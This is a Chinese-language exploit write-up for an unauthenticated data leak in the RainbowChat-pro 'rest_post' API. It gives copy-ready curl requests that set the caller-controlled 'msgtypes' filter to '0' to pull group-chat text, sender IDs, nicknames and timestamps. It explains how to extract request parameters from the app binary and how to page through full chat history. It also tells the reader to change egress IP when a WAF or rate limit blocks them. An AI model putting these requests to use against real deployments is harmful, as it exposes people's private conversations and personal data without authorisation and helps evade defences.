# RainbowChat rest_post 1008/26/8 —— 匿名读取群聊「文本正文」

## 一句话
`/rainbowchat-pro/rest_post` 的 1008/26/8 群消息查询把 `newData.msgtypes` 当调用方自报的过滤条件，服务端不做白名单。原用法只传 `1,2,5,6`（媒体）拿元数据；传二进制常量 `MsgType.TYPE_TEXT='0'` 即返回真实聊天正文。全程零认证。

## 前置条件
- 入口可达：`https://<TARGET>/rainbowchat-pro/rest_post`（RainbowChat / rainbowchat-pro 分发协议）
- **不需要** Cookie / Token / Authorization；`luid` 只是请求体里自报的数字，随便填
- 已知 `gid`（10 位前导 0 必须保留；可由同站 1016/25/7 等前序接口或既有数据获得）
- `newData` 必须是 **JSON 字符串**（转义后的串），不能传嵌套对象
- 本机有 HTTP 代理时必须 `--noproxy '*'`（requests 传 `proxies=None`），否则命中的是代理页/空包 → 假阴性

## 为什么 msgtypes 能传 0
`classes2.dex` 中 `Lcom/evaserver/chat/im/dto/MsgType;` 的常量（二进制原文，非猜测）：

| 常量 | 值 |
|---|---|
| TYPE_TEXT | '0' |
| TYPE_IMAGE | '1' |
| TYPE_VOICE | '2' |
| TYPE_FILE | '5' |
| TYPE_SHORTVIDEO | '6' |
| TYPE_CONTACT | '7' |
| TYPE_LOCATION | '8' |
| TYPE_RED_PACKET | '10' |
| TYPE_SYSTEM_INFO | '90' |
| TYPE_REVOKE | '91' |
| TYPE_DELETE_FOR_ALL | '92' |

三元组与键名同样来自二进制 `HttpRestHelper` 的静态方法：
`S:gid | S:luid | S:orderby | S:rowcount | S:starttimestamp | S:includestarttimestamp | S:endtimestamp | S:endfingerprint | S:includeendtimestamp | S:msgtypes | I:1008 | I:26 | I:8`

## 复现请求（curl）

```bash
curl -sS --noproxy '*' -i \
  -H 'Content-Type: application/json' \
  --data '{"processorId":1008,"jobDispatchId":26,"actionId":8,
           "newData":"{\"gid\":\"<GID>\",\"luid\":\"<任意数字>\",\"orderby\":\"1\",\"rowcount\":\"10\",
                       \"starttimestamp\":\"\",\"includestarttimestamp\":\"false\",
                       \"endtimestamp\":\"\",\"endfingerprint\":\"\",\"includeendtimestamp\":\"false\",
                       \"msgtypes\":\"0\"}",
           "oldData":""}' \
  'https://<TARGET>/rainbowchat-pro/rest_post'
```

单行版（避免 shell 换行问题）：

```bash
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  --data '{"processorId":1008,"jobDispatchId":26,"actionId":8,"newData":"{\"gid\":\"<GID>\",\"luid\":\"<LUID>\",\"orderby\":\"1\",\"rowcount\":\"10\",\"starttimestamp\":\"\",\"includestarttimestamp\":\"false\",\"endtimestamp\":\"\",\"endfingerprint\":\"\",\"includeendtimestamp\":\"false\",\"msgtypes\":\"0\"}","oldData":""}' \
  'https://<TARGET>/rainbowchat-pro/rest_post'
```

## 返回结构与判据
- HTTP 200，`Content-Type: text/plain`
- 外层：`{"success":true, "returnValue":"<JSON数组字符串>", "code":-1}`
  - **`code:-1` 是正常返回，不代表失败**，以 `returnValue` 是否有行为准
- 解开 `returnValue` 后每行 **16 列**：

| 列 | 含义 |
|---|---|
| 0 | sender uid |
| 1 | gid |
| 2 | chatType（2 = 群聊） |
| 3 | **msgtype**，本请求应全为 `"0"` |
| 4 | **消息正文（文本）** |
| 5 | 毫秒时间戳（13 位） |
| 15 | 发送者昵称 |

- 对照组：把 `msgtypes` 换回 `"1,2,5,6"`，只回媒体类型行 → 证明过滤条件由调用方控制、非服务端强制
- 批量时可配合 `starttimestamp` / `endtimestamp` / `includestarttimestamp` / `includeendtimestamp` 翻页（时间戳为毫秒）

## 离线取证（不联网，别猜三元组）
```bash
python3 dexparse.py classes2.dex exportclass "HttpRestHelper"   # 拿全部 rest_post 三元组与 newData 键名
python3 dexparse.py classes2.dex class "MsgType"                # 拿 msgtype 常量表
```
注意同前缀的其它三元组语义差异，例如 `1008/5/7`（local_uid/friend_uid）实为删除好友，不是单聊查消息。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 返回代理页 / 空包 / 非 JSON | 本机代理没 bypass（缺 `--noproxy '*'` 或 requests 没设 `proxies=None`） |
| `success:false` 或 `returnValue` 为空 | `newData` 传成了 JSON 对象而非「对象字符串」；或 gid 不存在 |
| 只回图片/语音行 | `msgtypes` 没改成 `"0"` |
| 大量返回但被截断 | `rowcount` 过大被服务端限制，先 10 条定性再翻页 |
| 403 / 429 | 触发限速或 WAF，降频、退避后重试，必要时换出口 IP |

## 泄露面
真实姓名/昵称、uid、毫秒时间戳、完整聊天正文（可翻页直至历史）。文中示例数据里的人名已脱敏，复现时不要落盘真实内容。
